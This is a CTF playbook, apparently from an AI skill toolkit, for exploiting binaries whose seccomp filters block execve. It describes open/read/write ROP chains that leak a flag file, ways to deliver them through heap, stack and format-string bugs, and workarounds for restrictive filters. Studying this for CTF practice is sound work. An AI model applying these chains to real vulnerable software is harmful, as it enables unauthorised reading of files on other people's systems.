# seccomp ORW playbook

When `execve`/`execveat` are blocked, you can't pop a shell — you **open the flag file, read it, write it to stdout**. This is the single most common modern CTF finisher.

---

## 1. Confirm it's an ORW jail

```bash
seccomp-tools dump ./chall            # feed stdin if it reads before installing the filter
```
Read the policy. Typical ORW allowlist: `openat`(often O_RDONLY-restricted via arg check), `read`, `write`(fd 1/2 only), `mmap`, `brk`, `exit(_group)`, `close`, sometimes `lseek`/`pread64`/`sendfile`/`getdents64`. `execve`, `execveat`, `open`(legacy) usually **absent** → use `openat`.

Watch the **argument checks** in the BPF: e.g. `write` restricted to `fd==1||fd==2`, `openat` flags `& 3 == 0` (O_RDONLY only), `mmap` prot must not be `PROT_EXEC`. Your chain must satisfy them.

The recon script flags this automatically:
```bash
scripts/recon.sh ./chall ./libc.so.6      # SECCOMP section
```

---

## 2. Build the chain

Import the helper once you have `libc.address` and a writable scratch buffer:

```python
import sys; sys.path.insert(0, "<skill>/scripts")
from orw_rop import orw_chain_at

buf   = heap_base + 0x500                 # any RW scratch you control
rop_ret = saved_return_slot              # where the chain starts executing (CPU pops this first)
chain = orw_chain_at(libc, buf, chain_addr=rop_ret, path=b"flag.txt")
payload = p64(fake_rbp) + chain           # if a leave;ret set rbp; else just `chain`
```

`orw_chain_at` appends the `"flag.txt\0"` string right after the chain and points RSI(openat) at it — no separate write needed. It also auto-handles `pop rdx ; pop rbx ; ret` and byte-scans `syscall ; ret`.

### The chain it emits (openat variant)
```
openat(AT_FDCWD, "flag.txt", O_RDONLY)   ; rax=257, rdi=-100, rsi=&path, rdx=0  -> fd=3
read(3, buf, 0x100)                       ; rax=0,  rdi=3,   rsi=buf, rdx=0x100
write(1, buf, 0x100)                      ; rax=1,  rdi=1,   rsi=buf, rdx=0x100
```
`AT_FDCWD = 0xffffffffffffff9c`. If the flag isn't in CWD, use an absolute path (`/flag`, `/home/ctf/flag.txt`, `/flag.txt` — check the Dockerfile).

---

## 3. Delivering the chain

The ORW chain is the **payload tail**; you still need a way to write it onto a saved return / pivot to it. Compose with the other playbooks:

- **Heap challenge** → `heap.md`: tcache-poison an alloc onto a saved return, write the chain, trigger the return (a "quit" menu path that makes a frame return is ideal).
- **Stack overflow** → `stack.md`: the chain simply *is* your ROP payload after the offset.
- **Format string** → `format-string.md`: `%n`-write the chain onto the stack, or overwrite a saved return one gadget at a time.

---

## 4. Variants when the simple chain is blocked

| Constraint | Do this |
|---|---|
| `write` only to fd 2 | `write(2, buf, n)` — stderr still reaches you if the launcher keeps `stderr` |
| no `write`, but `sendfile` allowed | `openat` flag, then `sendfile(1, fd, 0, 0x100)` |
| no `read`, but `mmap` allowed | `mmap` the fd (`openat` then `mmap(0,len,PROT_READ,MAP_PRIVATE,fd,0)`) and `write` the mapping |
| `openat` flags forced O_RDONLY | fine — we only read; make sure rdx(flags)=0 |
| `open` present, `openat` absent | swap: `open(path, 0)` = rax 2, rdi=&path, rsi=0 |
| getdents to find the name | `openat(".")` then `getdents64` if the filename is unknown |
| 2-arg only gadgets (no rdx control) | rdx often already large enough after a prior libc call; or use `pop rdx; pop rbx` / ret2csu |

---

## 5. Debug

- Chain crashes at the first syscall? Check `rax` gadget landed and `syscall;ret` is a real `0f 05 c3` (not `0f 05` followed by something else).
- `openat` returns `-13`/`-2`? Wrong path or flags nonzero — verify RSI points at your string and RDX=0. `gef> x/s $rsi` at the syscall.
- Reads nothing? fd wasn't 3 (something else was open). `openat` return is in `rax` — you can `read` from `rax` by piping it, but simplest is assume fd 3 on a fresh process; if not, dup or check.
- Nothing prints? `write` fd not allowed by the filter, or count 0. Re-read the BPF arg checks.
